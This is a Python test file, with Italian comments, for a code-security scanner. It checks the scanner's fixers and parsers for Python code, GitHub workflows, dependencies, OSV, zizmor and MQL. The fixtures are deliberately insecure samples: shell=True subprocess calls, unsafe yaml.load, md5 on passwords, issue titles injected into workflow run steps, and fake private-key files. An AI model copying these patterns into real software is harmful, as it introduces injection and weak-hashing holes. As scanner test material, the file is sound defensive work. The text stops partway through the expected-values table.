"""Gruppo 99: le funzioni troppo complesse divise in parti senza cambiare cosa fanno. Il comportamento di ogni
funzione divisa e' fissato qui su esempi che toccano ogni ramo, con i valori calcolati sulla v0.8.9 prima di
dividerla: correzioni del codice e dei workflow, dipendenze, OSV, zizmor, attestato, MQL, logica; strumenti web e
discord; binari, Tauri, Supabase, crittografia."""

import ast
import dataclasses
import hashlib
import json
import struct
import textwrap
from datetime import datetime, timezone

import pytest

from tcv import attestato, correzioni_codice, correzioni_workflow, deps
from tcv.binari import _macho, leggi
from tcv.config import Config
from tcv.context import build_context
from tcv.correzioni import Correzione, _blocchi_job
from tcv.deps import Dependency
from tcv.models import Severity
from tcv.tools import logic, mql, zizmor
from tcv.tools.base import ToolFailure
from tcv.tools.dependencies import online_findings
from tcv.tools.extra import parse_osv

# Le impronte qui sotto sono state prese prima dei messaggi in inglese: le traduzioni che un risultato salva a parte
# (message_en, trace_en, notes_en, notes_it) non contano; le controlla tests/test_lingua_messaggi.py.
_TRADUZIONI = {"message_en", "trace_en", "notes_en", "notes_it"}


def _senza_traduzioni(v):
    if isinstance(v, dict):
        return {k: _senza_traduzioni(x) for k, x in v.items() if k not in _TRADUZIONI}
    if isinstance(v, list):
        return [_senza_traduzioni(x) for x in v]
    if isinstance(v, tuple):
        return tuple(_senza_traduzioni(x) for x in v)
    return v


def _in_json(o):
    if dataclasses.is_dataclass(o) and not isinstance(o, type):
        return dataclasses.asdict(o)
    return getattr(o, "value", repr(o))


def _impronta(valore) -> str:
    testo = json.dumps(_senza_traduzioni(valore), sort_keys=True, ensure_ascii=False,
                       default=lambda o: _senza_traduzioni(_in_json(o)))
    return hashlib.sha1(testo.encode("utf-8"), usedforsecurity=False).hexdigest()[:16]


def _risultati(lista) -> list:
    return [f.to_dict() for f in lista]


# ------------------------------------------------------------ correzioni del codice
CODICE = '''\
import requests
import requests as rq
import yaml
import subprocess
import hashlib


def f(url, kw, testo, dati, nome, password, cmd, cache_key, algo, x):
    requests.get(url)
    rq.post(url, data=1)
    requests.get()
    requests.get(url,)
    requests.get(url, timeout=5)
    requests.get(url, **kw)
    requests.put(
        url,
        data=1,
    )
    requests.patch(url,
                   data=2)
    requests.head(url); requests.options(url)
    yaml.load(testo)
    yaml.load(testo, Loader=yaml.FullLoader)
    yaml.load(testo, yaml.SafeLoader)
    yaml.load_all(testo)
    y = (yaml
         .load(testo))
    subprocess.run("git status", shell=True)
    subprocess.run("git status", shell=True, check=True)
    subprocess.run("git diff",shell=True ,text=True)
    subprocess.run("dir", shell=True)
    subprocess.run("a.bat x", shell=True)
    subprocess.run("ls | wc", shell=True)
    subprocess.run(cmd, shell=True)
    subprocess.run("git log", shell=False)
    subprocess.run("git log", shell=(True))
    subprocess.run("", shell=True)
    subprocess.call("git   pull", shell = True)
    subprocess.check_output("git fetch", cwd=".", shell=True, text=True)
    subprocess.Popen("git fetch",
                     shell=True)
    hashlib.md5(nome.encode())
    hashlib.md5(password)
    hashlib.sha1(dati)
    hashlib.new("md5", cache_key)
    hashlib.new("sha256", x)
    hashlib.new(algo, x)
    hashlib.md5(nome, usedforsecurity=False)
    hashlib.md5(
        nome)
    return y
'''

CODICE_ROTTO = '''\
import requests


def f(y):
    requests.get(x for x in y)
'''


def _codice(testo, regole=None):
    note: list[str] = []
    vuole = (lambda r: True) if regole is None else (lambda r: r in regole)
    out = correzioni_codice.codice("pkg/m.py", testo, Correzione, note, vuole)
    return [(c.riga, c.regola, c.prima, c.dopo, c.dopo_la_riga) for c in out], note


def test_correzioni_del_codice_tutti_i_rami():
    out, note = _codice(CODICE)
    assert [(r, regola) for r, regola, *_ in out] == ATTESI["codice_righe"]
    assert _impronta([out, note]) == ATTESI["codice_impronta"]
    # una regola alla volta: le altre non toccano niente
    for regola in correzioni_codice.REGOLE:
        parziale, note_parziali = _codice(CODICE, {regola})
        assert {r for _, r, *_ in parziale} <= {regola}
        assert _impronta([parziale, note_parziali]) == ATTESI["codice_regola"][regola]


def test_correzioni_del_codice_file_che_si_romperebbe_o_illeggibile():
    assert _codice(CODICE_ROTTO) == ([], [("pkg/m.py: correzioni del codice non applicabili senza rompere il file: "
                                           "da fare a mano")])
    assert _codice("def (:\n") == ([], [])
    assert _codice("x = 1\n") == ([], [])


def test_file_sensibili_tutti_i_rami(tmp_path):
    (tmp_path / "keys").mkdir()
    (tmp_path / "keys" / "server.key").write_text("-----BEGIN " + "PRIVATE KEY-----\nabc\n", encoding="utf-8")  # spezzata: e' finta
    (tmp_path / "keys" / "pub.pem").write_text("-----BEGIN CERTIFICATE-----\n", encoding="utf-8")
    (tmp_path / "keys" / "priv.pem").write_text("-----BEGIN RSA " + "PRIVATE KEY-----\n", encoding="utf-8")
    tracciati = [".env", "config/.env", "keys/server.key", "keys/pub.pem", "keys/priv.pem", "id_rsa.pub",
                 ".env.example", "credentials.json", "a/credentials.json", "manca.key", "tests/x.pem", "app.py",
                 "store.jks", "service-account-prod.json"]

    def sensibili(gitignore):
        gi = tmp_path / ".gitignore"
        if gitignore is None:
            gi.unlink(missing_ok=True)
        else:
            gi.write_text(gitignore, encoding="utf-8")
        note: list[str] = []
        out = correzioni_codice.sensibili(tmp_path, tracciati, Correzione, note)
        return [dataclasses.astuple(c) for c in out], note

    casi = {"senza": sensibili(None), "vuoto": sensibili(""), "con": sensibili("node_modules\n*.pem\n/.env\n"),
            "tutti": sensibili("*.pem\n*.key\n.env\n/config/.env\ncredentials.json\n/a/credentials.json\n*.jks\n"
                               "service-account*.json\n")}
    assert _impronta(casi) == ATTESI["sensibili"]
    assert casi["tutti"][0][0][4] == "file-sensibili" and casi["tutti"][0][0][6] is not None  # solo git rm
    assert correzioni_codice.sensibili(tmp_path, ["app.py", "README.md"], Correzione, []) == []


# ------------------------------------------------------------ correzioni dei workflow
WF_INIEZIONI = """\
name: prove
on: [issues]
defaults:
  run:
    shell: bash
jobs:
  uno:
    runs-on: ubuntu-latest
    steps:
      - run: |
          echo ${{ github.event.issue.title }}
        env:
          A: b
      - run: echo nessuna espressione ${{ matrix.os }}
      - name: env su una riga
        env: {A: b}
        run: echo ${{ github.event.issue.body }}
      - name: env gia' con il valore
        env:
          ISSUE_TITLE: ${{ github.event.issue.title }}
          ALTRO: "x"
        run: echo "${{ github.event.issue.title }}" ${{ github.event.issue.title }} ${{ inputs.a }}
      - name: env in fondo
        run: echo ${{ steps.s.outputs.v }} ${{ needs.n.outputs.w }} ${{ github.event['x'] }}
        env:
          B: c
      - shell: python
        run: print("${{ github.event.issue.title }}")
      - run: >-
          echo ${{ github.event.comment.body }}
          echo ${{ github.event.comment.body }}

      - run: echo '${{ github.event.issue.title }}' ${{ github.event.issue.body }}
  due:
    runs-on: windows-latest
    defaults:
      run:
        shell: cmd
    steps:
      - run: echo ${{ github.event.issue.title }}
  tre:
    runs-on: windows-latest
    steps:
      - run: Write-Host ${{ github.event.issue.title }} "${{ github.head_ref }}"
        shell: pwsh
      - run: echo ${{ github.event.issue.title }}
  quattro:
    steps:
      - run: echo ${{ github.event.issue.title }}
"""


def _wf(fn, rel, testo):
    note: list[str] = []
    out = fn(rel, testo.splitlines(), Correzione, note, _blocchi_job)
    return [(c.riga, c.regola, c.prima, c.dopo, c.dopo_la_riga) for c in out], note


def test_iniezioni_tutti_i_rami():
    out, note = _wf(correzioni_workflow.iniezioni, ".github/workflows/p.yml", WF_INIEZIONI)
    assert [r for r, *_ in out] == ATTESI["iniezioni_righe"]
    assert _impronta([out, note]) == ATTESI["iniezioni"]
    assert any("una riga" in n for n in note) and any("python" in n for n in note)
    # senza job: il file intero e' il blocco
    senza_job = "steps:\n  - run: echo ${{ github.event.issue.title }}\n    shell: sh\n"
    assert _impronta(_wf(correzioni_workflow.iniezioni, ".github/workflows/s.yml", senza_job)) == \
        ATTESI["iniezioni_senza_job"]


WF_PERMESSI = {
    "spinge": "name: a\non: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: git push\n"
              "      - uses: softprops/action-gh-release@v2\n      - uses: peter-evans/create-pull-request@v6\n"
              "      # - uses: actions/deploy-pages@v4\n      - uses: actions/stale@v9 # commento\n",
    "jobs_in_cima": "jobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ciao\n",
    "commenti_prima": "# intestazione\n\non: push\n# nota\n\njobs:\n  b:\n    steps:\n"
                      "      - uses: actions/attest@v1\n",
    "attaccato": "on: push\njobs:\n    b:\n        steps:\n            - uses: github/codeql-action/analyze@v3\n",
    "ultimo": "on: push\njobs:",
    "riutilizzabile": "on: push\njobs:\n  b:\n    uses: org/repo/.github/workflows/x.yml@main\n",
    "github_script": "on: push\njobs:\n  b:\n    steps:\n      - uses: actions/github-script@v7\n",
    "con_permessi": "on: push\npermissions: {}\njobs:\n  b:\n    steps: []\n",
    "job_con_permessi": "on: push\njobs:\n  b:\n    permissions:\n      contents: read\n    steps: []\n",
    "senza_jobs": "on: push\nname: x\n",
    "misto": "on: push\njobs:\n  a:\n    permissions:\n      contents: read\n    steps: []\n  b:\n    steps:\n"
             "      - uses: aws-actions/configure-aws-credentials@v4\n      - run: docker push ghcr.io/x\n",
}


def test_permessi_tutti_i_rami():
    casi = {k: _wf(correzioni_workflow.permessi, ".github/workflows/w.yml", v) for k, v in WF_PERMESSI.items()}
    assert _impronta(casi) == ATTESI["permessi"]
    assert casi["con_permessi"] == casi["job_con_permessi"] == casi["senza_jobs"] == ([], [])
    assert "riutilizzabile" in casi["riutilizzabile"][1][0] and "github-script" in casi["github_script"][1][0]
    assert _wf(correzioni_workflow.permessi, "action.yml", WF_PERMESSI["spinge"]) == ([], [])


# ------------------------------------------------------------ dipendenze online
def _registro(url):
    dati = {
        "https://pypi.org/pypi/ritirato/json": {"releases": {
            "1.0": [{"upload_time_iso_8601": "2019-01-01T00:00:00Z", "yanked": True, "yanked_reason": ""},
                    {"upload_time_iso_8601": "2019-01-02T00:00:00Z", "yanked": True, "yanked_reason": "rotto"}],
            "0.9": [{"upload_time_iso_8601": "data sbagliata"}, {}]}},
        "https://pypi.org/pypi/ritirato-senza-motivo/json": {"releases": {"2.0": [{"yanked": True}]}},
        "https://pypi.org/pypi/vivo/json": {"releases": {"3.0": [{"upload_time_iso_8601": "2026-12-01T00:00:00Z",
                                                                  "yanked": False}]}},
        "https://pypi.org/pypi/vuoto/json": {"releases": None},
        "https://pypi.org/pypi/senza-versione/json": {"releases": {"1.0": [
            {"yanked": True, "upload_time_iso_8601": "2010-05-05T00:00:00Z"}]}},
        "https://registry.npmjs.org/cambiato": {
            "versions": {"1.0.0": {"_npmUser": {"name": "anna"}}, "1.1.0": {"_npmUser": {"name": "bruno"},
                                                                         "deprecated": "usa altro"},
                         "0.9.0": {"_npmUser": {"name": "anna"}}},
            "time": {"created": "2015-01-01T00:00:00Z", "modified": "2026-12-20T00:00:00Z",
                     "0.9.0": "2015-01-01T00:00:00Z", "1.0.0": "2016-01-01T00:00:00Z",
                     "1.1.0": "2017-01-01T00:00:00Z"}},
        "https://registry.npmjs.org/deprecato": {"deprecated": "si'", "versions": {"2.0.0": {}},
                                                 "time": {"2.0.0": "2026-11-01T00:00:00Z"}},
        "https://registry.npmjs.org/stesso": {
            "versions": {"1.0.0": {"_npmUser": {"name": "anna"}}, "2.0.0": {"_npmUser": {"name": "anna"}}},
            "time": {"1.0.0": "2020-01-01T00:00:00Z", "2.0.0": "nonunadata"}},
        "https://registry.npmjs.org/primo": {"versions": {"1.0.0": {"_npmUser": {"name": "c"}}}, "time": None},
        "https://registry.npmjs.org/vuoto": {},
    }
    return dati.get(url)


def test_dipendenze_online_tutti_i_rami():
    adesso = datetime(2026, 12, 21, tzinfo=timezone.utc)
    lista = [Dependency("ritirato", "1.0", "pypi", "requirements.txt"),
             Dependency("ritirato-senza-motivo", "2.0", "pypi", "requirements.txt"),
             Dependency("vivo", "3.0", "pypi", "requirements.txt"),
             Dependency("vuoto", "1.0", "pypi", "requirements.txt"),
             Dependency("senza-versione", None, "pypi", "pyproject.toml"),
             Dependency("sconosciuto", "1.0", "pypi", "requirements.txt"),
             Dependency("cambiato", "1.1.0", "npm", "package-lock.json"),
             Dependency("cambiato", "0.9.0", "npm", "package-lock.json"),
             Dependency("deprecato", "2.0.0", "npm", "package-lock.json"),
             Dependency("stesso", "2.0.0", "npm", "package-lock.json"),
             Dependency("primo", "1.0.0", "npm", "package-lock.json"),
             Dependency("vuoto", None, "npm", "package-lock.json"),
             Dependency("serde", "1.0.0", "cargo", "Cargo.lock")]
    risultati, controllati = online_findings(lista, adesso, fetch=_registro)
    assert controllati == ATTESI["online_controllati"]
    assert [(f.rule_id, f.package) for f in risultati] == ATTESI["online_regole"]
    assert _impronta(_risultati(risultati)) == ATTESI["online"]


# ------------------------------------------------------------ OSV
OSV = {"results": [
    {"source": {"path": "PROGETTO/package-lock.json"}, "packages": [
        {"package": {"name": "tar", "version": "1.2.0"},
         "vulnerabilities": [
             {"id": "GHSA-aaaa", "aliases": ["CVE-1"], "summary": "rotto",
              "affected": [{"package": {"name": "TAR"},
                            "ranges": [{"events": [{"introduced": "0"}, {"fixed": "1.3.0"}]}]},
                           {"package": {"name": "altro"}, "ranges": [{"events": [{"fixed": "9.0.0"}]}]}],
              "database_specific": {"severity": "HIGH"}},
             {"id": "CVE-1", "affected": [{"package": {"name": "tar"}, "ranges": [{"events": [{"fixed": "1.2.5"}]}]}]}],
         "groups": [{"ids": ["CVE-1", "GHSA-aaaa"], "max_severity": "7.5",
                     "experimentalAnalysis": {"GHSA-aaaa": {"called": False}, "CVE-1": {"called": False}}}]},
        {"package": {"name": "vecchio", "version": "0.1"},
         "vulnerabilities": [{"id": "RUSTSEC-1", "summary": "",
                              "affected": [{"database_specific": {"informational": "Unmaintained"}}],
                              "database_specific": {"severity": "critical"}}]},
        {"package": {"name": "senza", "version": None},
         "vulnerabilities": [{"id": "PYSEC-2", "database_specific": {"severity": "low"}}],
         "groups": [{"ids": ["PYSEC-2"], "max_severity": "0"}, {"ids": []}, {"ids": ["MANCA-3"],
                                                                             "max_severity": "4.0"}]},
        {"package": {"name": "chiamato", "version": "2"},
         "vulnerabilities": [{"id": "GHSA-b"}],
         "groups": [{"ids": ["GHSA-b"], "max_severity": "9.8", "experimentalAnalysis": {"GHSA-b": {"called": True}}}]},
    ]},
    {"source": None, "packages": None},
]}


def test_osv_tutti_i_rami(tmp_path):
    ctx = build_context(tmp_path)
    testo = json.dumps(OSV).replace("PROGETTO", tmp_path.as_posix())
    risultati = parse_osv(testo, ctx)
    assert [(f.rule_id, f.severity.value, f.fixed_in, f.path) for f in risultati] == ATTESI["osv_regole"]
    assert _impronta(_risultati(risultati)) == ATTESI["osv"]
    assert parse_osv("", ctx) == [] and parse_osv("{}", ctx) == []


# ------------------------------------------------------------ zizmor
ZIZMOR = [
    {"ident": "template-injection", "desc": "testo nel run",
     "determinations": {"severity": "High", "confidence": "Low"},
     "locations": [{"symbolic": {"kind": "Related", "key": {"Local": {"given_path": "x.yml"}}},
                    "concrete": {"location": {"start_point": {"row": 1}}}},
                   {"symbolic": {"kind": "Primary", "annotation": "qui",
                                 "key": {"Local": {"verbatim_path": ".github\\workflows\\ci.yml"}}},
                    "concrete": {"location": {"start_point": {"row": 9}}}}]},
    {"ident": "unpinned-uses", "desc": None, "determinations": {"severity": "informational", "confidence": "low"},
     "locations": [{"symbolic": {"key": {"Local": {"given_path": "action.yml"}}}, "concrete": {}}]},
    {"ident": "artipacked", "determinations": {"severity": "strana"}, "locations": []},
    {"ident": None, "ignored": False},
    {"ident": "excessive-permissions", "ignored": True},
    {"ident": "secrets-inherit", "determinations": {"severity": "Medium", "confidence": "High"},
     "locations": [{"symbolic": {"kind": "Primary", "key": {"Remote": {}}}, "concrete": {"location": {}}}]},
]


def test_zizmor_tutti_i_rami(tmp_path):
    ctx = build_context(tmp_path)
    risultati = zizmor.parse_zizmor(json.dumps(ZIZMOR), ctx)
    visti = [(f.rule_id, f.severity.value, f.path, f.line, f.category.value) for f in risultati]
    assert visti == ATTESI["zizmor_regole"]
    assert _impronta(_risultati(risultati)) == ATTESI["zizmor"]
    assert zizmor.parse_zizmor("", ctx) == [] and zizmor.parse_zizmor("null", ctx) == []
    with pytest.raises(ToolFailure):
        zizmor.parse_zizmor("{non json", ctx)


# ------------------------------------------------------------ dipendenze dai file
def test_collect_tutti_i_formati(tmp_path):
    from tests.test_catene import PNPM
    (tmp_path / "requirements.txt").write_text("requests\nnumpy==1.26.4\n-r altro.txt\n", encoding="utf-8")
    (tmp_path / "requirements-dev.txt").write_text("pytest===8.0\n", encoding="utf-8")
    (tmp_path / "pyproject.toml").write_text('[project]\ndependencies = ["rich==13.0", "click>=8", "-e x"]\n',
                                             encoding="utf-8")
    (tmp_path / "uv.lock").write_text('[[package]]\nname = "rich"\nversion = "13.1"\n', encoding="utf-8")
    (tmp_path / "Pipfile.lock").write_text(json.dumps({"default": {"Flask": {"version": "==3.0.0"}},
                                                       "develop": {"black": {}}}), encoding="utf-8")
    (tmp_path / "package-lock.json").write_text(json.dumps({"packages": {
        "": {}, "node_modules/axios": {"version": "1.7.0", "license": "MIT"},
        "node_modules/a/node_modules/b": {"version": "2.0.0", "license": {"type": "x"}, "dev": True},
        "lib/x": {"version": "0"}}}), encoding="utf-8")
    (tmp_path / "web").mkdir()
    (tmp_path / "web" / "pnpm-lock.yaml").write_text(PNPM, encoding="utf-8")
    (tmp_path / "Cargo.lock").write_text('[[package]]\nname = "app"\nversion = "0.1.0"\n\n'
                                         '[[package]]\nname = "serde"\nversion = "1.0.0"\nsource = "registry"\n',
                                         encoding="utf-8")
    (tmp_path / "go.mod").write_text("module x\n\nrequire (\n\tgithub.com/a/b v1.2.3\n"
                                     "\tgolang.org/x/net v0.1.0 // c\n)\n"
                                     "require example.com/z v2.0.0+incompatible\n", encoding="utf-8")
    (tmp_path / "rotto").mkdir()
    (tmp_path / "rotto" / "poetry.lock").write_text("[[package]\nnome", encoding="utf-8")
    (tmp_path / "rotto" / "Pipfile.lock").write_text("{non json", encoding="utf-8")
    (tmp_path / "rotto" / "uv.lock").write_text('[[package]]\nversion = "1"\n', encoding="utf-8")
    trovate = deps.collect(build_context(tmp_path))
    assert [(d.ecosystem, d.name, d.version, d.source, d.direct, d.licenses) for d in trovate] == ATTESI["collect"]


def test_licenze_npm_e_python(tmp_path, monkeypatch):
    nm = tmp_path / "node_modules"
    (nm / "a").mkdir(parents=True)
    (nm / "a" / "package.json").write_text('{"license": "MIT"}', encoding="utf-8")
    (nm / "b").mkdir()
    (nm / "b" / "package.json").write_text('{"license": {"type": "ISC"}}', encoding="utf-8")
    (nm / "c").mkdir()
    (nm / "c" / "package.json").write_text("{rotto", encoding="utf-8")

    class Esito:
        def __init__(self, stdout):
            self.stdout = stdout

    for uscita in ('{"rich": ["MIT", "MIT License"], "click": []}', "non json", ""):
        monkeypatch.setattr(deps, "run", lambda *a, uscita=uscita, **k: Esito(uscita))
        lista = [Dependency("rich", "13", "pypi", "r"), Dependency("click", "8", "pypi", "r"),
                 Dependency("gia", "1", "pypi", "r", ["BSD"]), Dependency("a", "1", "npm", "p"),
                 Dependency("b", "1", "npm", "p"), Dependency("c", "1", "npm", "p"), Dependency("d", "1", "npm", "p"),
                 Dependency("e", "1", "npm", "p", ["Apache-2.0"])]
        note = deps.fill_licenses(lista, build_context(tmp_path), "python-finto")
        assert [note, [d.licenses for d in lista]] == ATTESI["licenze"][uscita]
    assert deps.fill_licenses([Dependency("a", "1", "npm", "p")], build_context(tmp_path / "node_modules" / "c"),
                              "x") == []


# ------------------------------------------------------------ attestato
def _report(cartella, findings, **altro):
    cartella.mkdir(parents=True, exist_ok=True)
    (cartella / "report.json").write_text(json.dumps({"findings": findings, **altro}), encoding="utf-8")
    return cartella


def test_attestato_pagina_intera(tmp_path, monkeypatch):
    class Adesso(datetime):
        @classmethod
        def now(cls, tz=None):
            return datetime(2026, 12, 24, 12, 0, tzinfo=tz)

    monkeypatch.setattr(attestato, "datetime", Adesso)
    monkeypatch.setattr(attestato, "__version__", "9.9.9")
    pieno = _report(tmp_path / "pieno", [
        {"status": "active", "severity": "critical", "category": "security", "tool": "x", "path": "a.py", "line": 3,
         "message": "  molto\n  lungo <b> " * 40},
        {"status": "active", "severity": "high", "category": "secret", "tool": "y", "path": None, "line": None,
         "message": None},
        {"status": "suppressed", "severity": "high", "category": "security"},
        {"status": "active", "severity": "high", "category": "quality"},
        {"status": "active", "severity": "low", "category": "dependency", "in_test": True},
        {"status": "active", "severity": "medium", "category": "supply-chain"},
        {"status": "active", "severity": "info", "category": "security"}],
        project={"commit": "abc<1>"}, scores={"security": 77}, version="0.8.9", started="ieri",
        tools=[{"name": "bandit", "state": "ok", "version": "1.8"}, {"name": "z", "state": "ok"},
               {"name": "w", "state": "skipped"}])
    (pieno / "sbom.cdx.json").write_text("{}", encoding="utf-8")
    vuoto = _report(tmp_path / "progetto" / "tcv-report", [], project="non un dizionario")
    molti = _report(tmp_path / "molti", [{"status": "active", "severity": "high", "category": "security", "tool": "t",
                                          "path": "p", "line": n, "message": f"m{n}"} for n in range(30)],
                    root="C:/x/Progetto <y>")
    pagine = {"pieno": attestato.crea(pieno), "nome": attestato.crea(pieno, "THE <QUANT>"),
              "vuoto": attestato.crea(vuoto), "molti": attestato.crea(molti)}
    pagine = {k: v.replace(str(tmp_path), "TMP").replace(tmp_path.as_posix(), "TMP") for k, v in pagine.items()}
    assert "<title>Attestato di verifica del codice - progetto</title>" in pagine["vuoto"]
    assert "Progetto &lt;y&gt;" in pagine["molti"] and pagine["molti"].count("<tr><td>high</td>") == 25
    impronte = {k: v for k, v in pagine.items() if k != "pieno"}
    assert {k: _impronta(v.replace(hashlib.sha256((pieno / "report.json").read_bytes()).hexdigest(), "H"))
            for k, v in impronte.items()} == ATTESI["attestato"]
    assert _impronta(pagine["pieno"].replace(hashlib.sha256((pieno / "report.json").read_bytes()).hexdigest(), "H")) \
        == ATTESI["attestato_pieno"]
    with pytest.raises(ValueError):
        attestato.crea(tmp_path / "manca")


# ------------------------------------------------------------ MQL
MQL = r"""
#import "kernel32.dll"
#import "user32.DLL"
#import
CTrade trade;
CTrade *t2;
double Ask2 = 0;
bool Buy(double lots) { return true; }
int OrderSend(string s) { return 0; }
void OnInit() {
   Buy(0.1);
   trade.OrderClose(1, 1);
   obj->PositionClose(1);
   trade.Buy(0.1, _Symbol, Ask, 0, 0);
   trade.Sell(0.1, _Symbol, Bid, 1.0, 2.0)
   ;
   if(trade.PositionOpen(_Symbol, ORDER_TYPE_BUY, 0.1, Ask, 0.0)) Print("ok");
   for(int i=0;i<3;i++) trade.PositionModify(i, 0, 0);
   else trade.PositionClose(1);
   x = trade.BuyLimit(0.1, 1.0, _Symbol, 0);
   OrderSend(Symbol(), OP_BUY, 0.1, Ask, 500, 0, 0, "c", 0);
   OrderSend(Symbol(), OP_BUY, 0.1, Ask, 3, 1.0, 2.0, "c", 7);
   trade.SetDeviationInPoints(250);
   trade.SetDeviationInPoints(5);
   while(true) { trade.Buy(0.1); }
   while(x > 0) { trade.Sell(0.1); break; }
   while(y) Print("x");
}
void OnTick() {
   Sleep(100);
   if(Ask == Bid || Close[1] != Open[0] || SymbolInfoDouble(_Symbol, SYMBOL_BID) == 1.0) {}
   double sl = 0;
"""

MQL4 = """
void OnTick() {
   int t = OrderSend(Symbol(), OP_BUY, 0.1, Ask, 3, 0, 0, "c");
   OrderClose(t, 0.1, Bid, 3);
   if (IsTradeAllowed() && AccountFreeMargin() > 0 && MarketInfo(Symbol(), MODE_STOPLEVEL) > 0) {}
   Sleep(5);
}
"""


def test_mql_tutti_i_rami():
    casi = {"mq5": mql.analizza("ea.mq5", MQL), "mqh": mql.analizza("lib.mqh", MQL.replace("CTrade", "CAltro")),
            "mq4": mql.analizza("ea.mq4", MQL4), "vuoto": mql.analizza("x.mq4", "")}
    assert {k: [(f.rule_id, f.line) for f in v] for k, v in casi.items()} == ATTESI["mql_regole"]
    assert _impronta({k: _risultati(v) for k, v in casi.items()}) == ATTESI["mql"]


# ------------------------------------------------------------ logica
LOGICA = """
import os
s = " a "
s.strip()
s.replace("a")
s.replace("a", "b")
os.path.join("a", "b")
df.fillna(0, inplace=True)
df.fillna(0, inplace=False)
f().strip()
sorted(x)
print(x)
if a == 1.0 or 2.5 != b or a == b < 1.5:
    pass
for x in lista:
    lista.append(1)
for x in lista:
    if x:
        lista.remove(x)
        break
for x in d:
    del d[x]
for x in d:
    del d[x]
    return
for x in a.b:
    a.b.pop()
for x in f():
    pass
for x in lista:
    altro.append(x)
    for y in lista:
        with z:
            lista.clear()
"""


def test_logica_tutti_i_rami():
    risultati = logic.check_source(LOGICA)
    assert [(r, n, s.value) for r, n, _m, s in risultati] == ATTESI["logica"]
    assert _impronta(risultati) == ATTESI["logica_impronta"]
    assert logic.check_source("def (:") == [] and logic.check_source("\0") == []


# valori calcolati sul codice della v0.8.9, prima di dividere le funzioni
ATTESI: dict = {'attestato': {'molti': '7f3b72510f0278fc', 'nome': '17e00984629fcc92', 'vuoto': '8e021ffefd8841ff'},
 'attestato_pieno': '92054ef65f2ab1d7',
 'codice_impronta': '4293e0298d761dba',
 'codice_regola': {'shell-fisso': '2e6757df450eae38',
                   'timeout-mancante': 'ad7567bf8bdcbe51',
                   'usedforsecurity': '875c11b505ac8859',
                   'yaml-load': '8213d1fa3df164d1'},
 'codice_righe': [(9, 'timeout-mancante'),
                  (10, 'timeout-mancante'),
                  (11, 'timeout-mancante'),
                  (12, 'timeout-mancante'),
                  (21, 'timeout-mancante'),
                  (22, 'yaml-load'),
                  (25, 'yaml-load'),
                  (28, 'shell-fisso'),
                  (29, 'shell-fisso'),
                  (30, 'shell-fisso'),
                  (38, 'shell-fisso'),
                  (39, 'shell-fisso'),
                  (42, 'usedforsecurity'),
                  (45, 'usedforsecurity'),
                  (17, 'timeout-mancante')],
 'collect': [('cargo', 'serde', '1.0.0', 'Cargo.lock', False, []),
             ('golang', 'example.com/z', 'v2.0.0+incompatible', 'go.mod', True, []),
             ('golang', 'github.com/a/b', 'v1.2.3', 'go.mod', True, []),
             ('golang', 'golang.org/x/net', 'v0.1.0', 'go.mod', True, []),
             ('npm', '@scope/tool', '1.0.0', 'web/pnpm-lock.yaml', True, []),
             ('npm', 'axios', '1.7.0', 'package-lock.json', True, ['MIT']),
             ('npm', 'b', '2.0.0', 'package-lock.json', False, []),
             ('npm', 'jszip', '2.7.0', 'web/pnpm-lock.yaml', False, []),
             ('npm', 'pako', '1.0.11', 'web/pnpm-lock.yaml', False, []),
             ('npm', 'zip-local', '0.3.5', 'web/pnpm-lock.yaml', True, []),
             ('pypi', 'black', None, 'Pipfile.lock', False, []),
             ('pypi', 'click', None, 'pyproject.toml', True, []),
             ('pypi', 'Flask', '3.0.0', 'Pipfile.lock', False, []),
             ('pypi', 'numpy', '1.26.4', 'requirements.txt', True, []),
             ('pypi', 'pytest', '=8.0', 'requirements-dev.txt', True, []),
             ('pypi', 'requests', None, 'requirements.txt', True, []),
             ('pypi', 'rich', '13.0', 'pyproject.toml', True, [])],
 'iniezioni': 'be5f252a37d9035f',
 'iniezioni_righe': [11, 12, 22, 19, 24, 25, 30, 31, 32, 44, 44, 46, 46],
 'iniezioni_senza_job': '80f1bd3052a41900',
 'licenze': {'': [['2 pacchetti Python non installati in python-finto: licenza sconosciuta'],
                  [[], [], ['BSD'], ['MIT'], [], [], [], ['Apache-2.0']]],
             'non json': [['2 pacchetti Python non installati in python-finto: licenza sconosciuta'],
                          [[], [], ['BSD'], ['MIT'], [], [], [], ['Apache-2.0']]],
             '{"rich": ["MIT", "MIT License"], "click": []}': [
                 ['1 pacchetti Python non installati in python-finto: licenza sconosciuta'],
                 [['MIT', 'MIT License'], [], ['BSD'], ['MIT'], [], [], [], ['Apache-2.0']]]},
 'logica': [('result-discarded', 4, 'medium'),
            ('result-discarded', 6, 'medium'),
            ('result-discarded', 9, 'medium'),
            ('result-discarded', 10, 'medium'),
            ('result-discarded', 11, 'medium'),
            ('mutated-while-iterating', 16, 'medium'),
            ('mutated-while-iterating', 22, 'medium'),
            ('mutated-while-iterating', 27, 'medium'),
            ('mutated-while-iterating', 34, 'medium'),
            ('mutated-while-iterating', 34, 'medium'),
            ('float-equality', 13, 'low'),
            ('float-equality', 13, 'low')],
 'logica_impronta': 'ea185c7112825518',
 'mql': '81f23abd08276ad9',
 'mql_regole': {'mq4': [('mql-senza-stop-loss', 3),
                        ('mql-magic-zero', 3),
                        ('mql-esito-ignorato', 4),
                        ('mql-sleep-ontick', 6)],
                'mq5': [('mql-esito-ignorato', 13),
                        ('mql-esito-ignorato', 14),
                        ('mql-senza-stop-loss', 14),
                        ('mql-esito-ignorato', 15),
                        ('mql-senza-stop-loss', 17),
                        ('mql-esito-ignorato', 18),
                        ('mql-esito-ignorato', 19),
                        ('mql-senza-stop-loss', 20),
                        ('mql-esito-ignorato', 21),
                        ('mql-esito-ignorato', 22),
                        ('mql-esito-ignorato', 25),
                        ('mql-senza-stop-loss', 25),
                        ('mql-esito-ignorato', 26),
                        ('mql-senza-stop-loss', 26),
                        ('mql-magic-zero', 5),
                        ('mql-sleep-ontick', 30),
                        ('mql-confronto-prezzi', 31),
                        ('mql-confronto-prezzi', 31),
                        ('mql-confronto-prezzi', 31),
                        ('mql-senza-controllo-margine', 9),
                        ('mql-livello-stop', 9),
                        ('mql-trading-permesso', 9),
                        ('mql-slittamento', 21),
                        ('mql-slittamento', 23),
                        ('mql-ordini-in-ciclo', 25),
                        ('mql-dll', 2),
                        ('mql-dll', 3)],
                'mqh': [('mql-esito-ignorato', 13),
                        ('mql-esito-ignorato', 14),
                        ('mql-senza-stop-loss', 14),
